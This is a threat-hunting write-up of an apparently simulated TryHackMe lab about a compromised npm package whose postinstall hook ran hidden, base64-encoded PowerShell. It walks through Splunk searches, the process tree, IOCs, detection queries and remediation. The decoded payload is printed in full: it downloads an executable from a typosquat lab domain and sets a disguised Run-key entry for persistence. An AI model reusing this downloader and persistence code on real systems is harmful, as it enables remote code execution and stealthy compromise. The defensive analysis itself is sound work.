# Threat Hunt: Health Hazard (npm Supply-Chain Compromise)

| | |
|---|---|
| **Platform** | TryHackMe Threat Hunting Simulator |
| **Difficulty** | Easy |
| **Result** | Hypothesis **proven** · 322 pts · 16 min |
| **Scores** | Tactics/techniques 100% · Compromised assets 100% · IOCs 50% (3/6) |
| **Tools** | Splunk (Sysmon + Windows Security logs), CyberChef / `base64 -d \| iconv` |
| **MITRE** | T1195.002 · T1059.001 · T1027 · T1105 · T1547.001 · T1036 |

## Scenario

PawPressMe co-founder Tom Whiskers (interim IT) built the company's first website by following a tutorial and installing a few npm packages. Afterward, an unknown file appeared on his machine. It wasn't part of the tutorial and it never ran.

Threat intel described a supply-chain campaign: attackers gain maintainer access to under-maintained npm/PyPI libraries, then ship "minor" releases with post-install payloads.

**Hypothesis:** An attacker used a compromised third-party package to get initial access, quietly staged a payload for later execution, and set up persistence.

## Hunt approach

1. **Turn the intel into search terms.** The IOCs gave a package name, a domain, a dropped-file name and a registry value. Each one became a Splunk pivot.
2. **Map the environment first.** `stats count by ComputerName, EventCode` showed 3 hosts (paw-tom, paw-tabitha, paw-penny) and which Sysmon event types each one had. Every event carried the same `host` value, so I filtered on `ComputerName` instead.
3. **Follow the process tree.** I started from the `npm install` and walked parent → child → grandchild with Sysmon EID 1.
4. **Decode, then pivot again.** Decoding the PowerShell exposed the download and the persistence logic, so I searched for EID 22 (DNS) and EID 13 (registry).
5. **Scope.** I grouped every IOC hit by host and reviewed all EID 3 network connections to check for spread.

### Key searches

```spl
index=* | stats count by ComputerName, EventCode

index=* CommandLine="*healthchk-lib*"
| table _time ComputerName User ParentImage Image CommandLine

index=* EventCode=1 (ParentImage="*node.exe" OR ParentImage="*cmd.exe")
| table _time ComputerName ParentImage ParentCommandLine Image CommandLine | sort _time

index=* ComputerName="paw-tom" EventCode IN (11,13,22)
  ("SystemHealthUpdater" OR "Windows Update Monitor" OR "wlndows")
| table _time EventCode Image TargetFilename TargetObject Details QueryName | sort _time

index=* ("healthchk-lib" OR "wlndows" OR "SystemHealthUpdater" OR "Windows Update Monitor")
| stats count values(EventCode) by ComputerName
```

## Attack chain

**Full process tree (paw-tom, 2025-06-21):**

```
powershell.exe                                   (Tom's terminal)
└─ node.exe  npm-cli.js install healthchk-lib@1.0.1          10:58:24  EID 1
   └─ cmd.exe /d /s /c powershell.exe -NoP -W Hidden -EncodedCommand <b64>   10:58:27  EID 1
      └─ powershell.exe -NoP -W Hidden -EncodedCommand <b64>               10:58:27  EID 1
         ├─ DNS query: global-update.wlndows.thm                            10:58:29  EID 22
         └─ RegSetValue: ...\CurrentVersion\Run\Windows Update Monitor      10:58:29  EID 13
```

### Stage 1: Initial Access (T1195.002, Compromise Software Supply Chain)
At **10:58:24**, Tom ran `npm install healthchk-lib@1.0.1` from PowerShell on **paw-tom**. The package's `package.json` defines a `postinstall` script, and npm runs it automatically when the install finishes. Nothing beyond the install was needed from the user.

```
"C:\Program Files\nodejs\node.exe" "C:\Program Files\nodejs/node_modules/npm/bin/npm-cli.js" install healthchk-lib@1.0.1
```

### Stage 2: Execution and payload staging (T1059.001, T1027, T1105)
Three seconds later, the postinstall hook had **node.exe** start **cmd.exe**, and cmd.exe launched a hidden PowerShell with a base64 (UTF-16LE) encoded command. The decoded payload:

```powershell
$dest = "$env:APPDATA\SystemHealthUpdater.exe"
$url  = "http://global-update.wlndows.thm/SystemHealthUpdater.exe"
Invoke-WebRequest -Uri $url -OutFile $dest

$encoded = [Convert]::ToBase64String([Text.Encoding]::Unicode.GetBytes("Start-Process '$dest'"))
$runCmd  = 'powershell.exe -NoP -W Hidden -EncodedCommand ' + $encoded
Set-ItemProperty -Path 'HKCU:\Software\Microsoft\Windows\CurrentVersion\Run' `
    -Name 'Windows Update Monitor' -Value $runCmd
```

At **10:58:29**, a Sysmon EID 22 shows powershell.exe resolving **global-update.wlndows.thm**. The domain typosquats "windows" by swapping the "i" for an "l". The payload came over plain HTTP on port 80.

### Stage 3: Persistence (T1547.001, Registry Run Keys; T1036, Masquerading)
At the same second, the script wrote a Run value disguised as a Windows component:

```
TargetObject: HKU\S-1-5-21-1966530601-3185510712-10604624-500\Software\Microsoft\Windows\CurrentVersion\Run\Windows Update Monitor
Details:      powershell.exe -NoP -W Hidden -EncodedCommand UwB0AGEAcgB0AC0AUAByAG8AYwBlAHMAcwAgACcAQwA6AFwAVQBzAGUAcgBzAFwAQQBkAG0AaQBuAGkAcwB0AHIAYQB0AG8AcgBcAEEAcABwAEQAYQB0AGEAXABSAG8AYQBtAGkAbgBnAFwAUwB5AHMAdABlAG0ASABlAGEAbAB0AGgAVQBwAGQAYQB0AGUAcgAuAGUAeABlACcA
Decoded:      Start-Process 'C:\Users\Administrator\AppData\Roaming\SystemHealthUpdater.exe'
```

This answers the scenario's "file that just waited." The installer only **downloads** the exe. The Run key **executes** it at the next logon. No process-creation event exists for SystemHealthUpdater.exe, so the payload was staged but hadn't run yet.

The SID ends in **-500**, which is the built-in **Administrator** account. Tom was doing everyday development as a full admin, so the payload will run with admin rights when it fires.

## Scope

| Item | Finding |
|---|---|
| Compromised host | **paw-tom** only (all IOC hits) |
| Compromised user | Tom Whiskers (tom@pawpress.me), running as local Administrator |
| Other hosts | paw-tabitha, paw-penny: no IOC matches; network traffic was Slack plus one internal svchost connection |
| Lateral movement | None observed; no paw-tom connections to pawbackup (10.10.50.5) or other LAN hosts |
| Time to persistence | **5 seconds** from install to Run key, fully automated |

## IOCs

| Type | Value |
|---|---|
| npm package | `healthchk-lib@1.0.1` (malicious `postinstall` in package.json) |
| PowerShell command | `powershell.exe -NoP -W Hidden -EncodedCommand JABkAGUAcwB0...` (spawned by `cmd.exe /d /s /c`, parent node.exe) |
| Decoded command | `Invoke-WebRequest -Uri http://global-update.wlndows.thm/SystemHealthUpdater.exe -OutFile $env:APPDATA\SystemHealthUpdater.exe` + `Set-ItemProperty` on the Run key |
| Registry path | `HKCU\Software\Microsoft\Windows\CurrentVersion\Run` (`HKU\S-1-5-21-1966530601-3185510712-10604624-500\...`) |
| Registry value name | `Windows Update Monitor` |
| Registry value data | `powershell.exe -NoP -W Hidden -EncodedCommand <Start-Process SystemHealthUpdater.exe>` |
| File | `C:\Users\Administrator\AppData\Roaming\SystemHealthUpdater.exe` |
| Domain / URL | `global-update.wlndows.thm` · `http://global-update.wlndows.thm/SystemHealthUpdater.exe` (HTTP/80) |

## Detection ideas

```spl
`comment("Package manager spawning a shell or PowerShell")`
index=* EventCode=1 ParentImage IN ("*\\node.exe","*\\python.exe","*\\pip.exe")
  Image IN ("*\\cmd.exe","*\\powershell.exe","*\\pwsh.exe")

`comment("Hidden + encoded PowerShell")`
index=* EventCode=1 Image="*\\powershell.exe" CommandLine="*-W*Hidden*" CommandLine="*-Enc*"

`comment("Run key written by PowerShell")`
index=* EventCode=13 TargetObject="*\\CurrentVersion\\Run\\*" Image="*\\powershell.exe"
```

## Recommendations

- **Contain:** isolate paw-tom. Delete the `Windows Update Monitor` Run value and `SystemHealthUpdater.exe`, then uninstall `healthchk-lib`.
- **Block:** sinkhole or block `wlndows.thm` at DNS and the proxy, and hunt for the domain across the whole environment.
- **Credentials:** rotate everything reachable from paw-tom: npm/GitHub tokens, browser sessions, and any secrets in the website project.
- **Prevent:** use lockfiles and pin versions; run `npm install --ignore-scripts` (or `npm config set ignore-scripts true`) and allow scripts only for packages that need them. Add `npm audit` and a dependency scanner to the workflow.
- **Least privilege:** stop daily development under the built-in Administrator account.
- **Detect:** deploy the three detections above, and alert on newly registered lookalike domains.

## What went well
- Turned every intel IOC into a Splunk pivot and mapped the hosts and event types before hunting.
- Decoded both layers of encoded PowerShell, which explained why the payload "just waited."
- Scoped the incident to one host and confirmed no lateral movement.
- 100% on tactics/techniques and compromised assets.

## What to improve (from the AI review: IOCs 50%)
- **List every command-line IOC in full.** I left out the full **PowerShell command**, the **decoded command**, and the **full registry path** as separate IOCs, which cost half the IOC score. Next time, every observable that appears in a stage description also goes in that stage's IOC list, word for word.
- **Document the complete process tree** (parent → child → grandchild with full command lines) in every stage, not only in the summary.
- **Don't abbreviate identifiers.** Write the full registry key with the SID, and name the executing process for each observable.
- **Link each stage to the previous one** explicitly so reviewers don't have to infer the chain.
- **Check timestamps before submitting.** Stage 1 was saved as 8:58:24 **PM** instead of 10:58:24 AM.
